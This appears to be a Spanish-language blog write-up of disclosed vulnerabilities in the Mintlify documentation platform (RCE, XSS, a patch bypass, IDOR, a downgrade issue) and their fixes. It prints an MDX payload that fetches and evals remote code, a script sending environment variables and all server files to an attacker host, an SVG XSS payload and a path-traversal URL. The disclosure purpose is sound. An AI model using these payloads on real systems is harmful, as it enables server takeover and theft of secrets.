---
translationKey: "discord-vercel-twitter-was-hacked"
title: "El ataque a la cadena de suministro de Mintlify"
description: "Cómo tres investigadores encontraron un RCE y dos bugs de XSS en la plataforma de documentación de Mintlify."
lang: es
draft: false
tags: ["CVE", "Bug Bounty"]
published: 2025-12-22
---

A finales de 2025, xyzeva, hackermon y MDL encontraron una serie de vulnerabilidades en Mintlify, la plataforma de documentación que usan Discord, Twitter, Vercel y Cursor. La grave era ejecución remota de código en los servidores de Mintlify. El resto les permitía ejecutar JavaScript en dominios de clientes.

Los bugs funcionaban así.

## Qué hace Mintlify

Mintlify aloja documentación construida a partir de MDX, que es Markdown con JSX mezclado. Eso significa que los archivos pueden contener expresiones JavaScript, y esas expresiones tienen que renderizarse en algún sitio. Para la generación de páginas estáticas, Mintlify las renderiza en el servidor.

Esa es la parte que xyzeva miró primero.

## RCE: CVE-2025-67843

xyzeva quería saber si una expresión MDX podía ejecutar código arbitrario durante el renderizado del lado del servidor. El payload de prueba era pequeño:

```jsx
{
  !!fetch("https://attacker.kibty.town")
    .then((r) => r.text())
    .then((c) => eval(c));
}
```

Al desplegarlo y visitar la página se producía una petición desde una IP de Vercel/Amazon. El código se estaba ejecutando en el servidor.

A partir de ahí, un script más grande exfiltraba variables de entorno y archivos de la aplicación:

```javascript
const exfil = (data) =>
  fetch("https://attacker.kibty.town", {
    method: "POST",
    body: JSON.stringify(data),
  });
exfil({ files: [{ name: ".env.json", content: JSON.stringify(process.env) }] });
try {
  import("fs").then(async (a) => {
    const arr = [];
    for (const filename of a.readdirSync(".", { recursive: true })) {
      if (a.lstatSync(filename).isDirectory()) continue;
      const content = a.readFileSync(filename, "utf-8");
      arr.push({ name: filename, content });
    }
    console.log(arr.length);
    await exfil({ files: arr });
    console.log("done exfiling");
  });
} catch (error) {
  exfil(error);
}
```

Eso daba acceso completo al entorno del servidor: variables de entorno, archivos fuente, lo que hubiera en disco. Con eso, un atacante podía envenenar la caché de Next.js de cualquier sitio de cliente, lanzar XSS masivo en dominios de clientes, tirar sitios abajo o disparar exportaciones a PDF.

## XSS dirigido: CVE-2025-67842

El segundo bug estaba en una ruta para imágenes estáticas: `/_mintlify/static/[subdomain]/{...path}`. Servía assets desde un repositorio, y xyzeva preguntó si podía servir assets desde otra organización.

Podía. Esta URL devolvía un SVG alojado bajo otra org de Mintlify:

```
https://discord.com/_mintlify/static/evascoolcompany/xss.svg
```

El SVG contenía un payload:

```xml
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(window.origin);"/>
```

Visitar la URL lo ejecutaba. Eso es XSS de un clic en cualquier dominio de cliente, y explotación total en empresas que no delimitaban bien sus cookies o que alojaban la documentación en un subpath.

## El bypass del parche: CVE-2025-67845

Mintlify parcheó el XSS. xyzeva leyó el parche y vio que no manejaba el path traversal codificado en URL.

Esta URL lo sorteaba:

```
https://discord.com/_mintlify/static/discord/images/create-team-owned-app.png%2F..%2F..%2F..%2Fevascoolcompany%2Fxss.svg
```

El payload se ejecutaba otra vez.

## Los bugs menores

El IDOR de GitHub (CVE-2025-67844) venía de que Mintlify no validaba los campos de propietario y nombre del repositorio en su API. Un usuario podía apuntarlos a cualquier repositorio autorizado y leer los detalles de commits nuevos.

El problema del downgrade (CVE-2025-67846) tenía que ver con despliegues antiguos. Mintlify despliega en Vercel, y los despliegues antiguos vulnerables no se eliminaban. Cualquiera que conociera un ID de despliegue, una rama o un ref podía apuntar a la versión que todavía tenía el bug.

## El arreglo

Mintlify parcheó todo tras la divulgación. Los cambios dejaron de parsear expresiones MDX no simples durante el SSR, bloquearon el acceso a assets fuera de la misma organización, añadieron comprobaciones de path traversal, validaron el acceso a repositorios de GitHub y pusieron contraseñas en los despliegues de preview mientras purgaban los antiguos.

## Qué saco de todo esto

El RCE es el que asusta, pero el patrón es común: una funcionalidad que evalúa contenido de usuario en el servidor, una ruta que confía en un parámetro de path y un parche que maneja la entrada obvia pero no la codificada. Nada de eso es exótico. Es el tipo de cosa que encuentras leyendo la ruta y preguntándote qué pasa si la entrada no es lo que el desarrollador esperaba.

## Fuentes

- [How to Hack Discord, Vercel, and More with One Easy Trick](https://kibty.town/blog/mintlify/)
- [hackermon's write-up](https://gist.github.com/hackermondev/5e2cdc32849405fff6b46957747a2d28)
- [Redacted by Counsel: A supply chain postmortem](https://heartbreak.ing/)
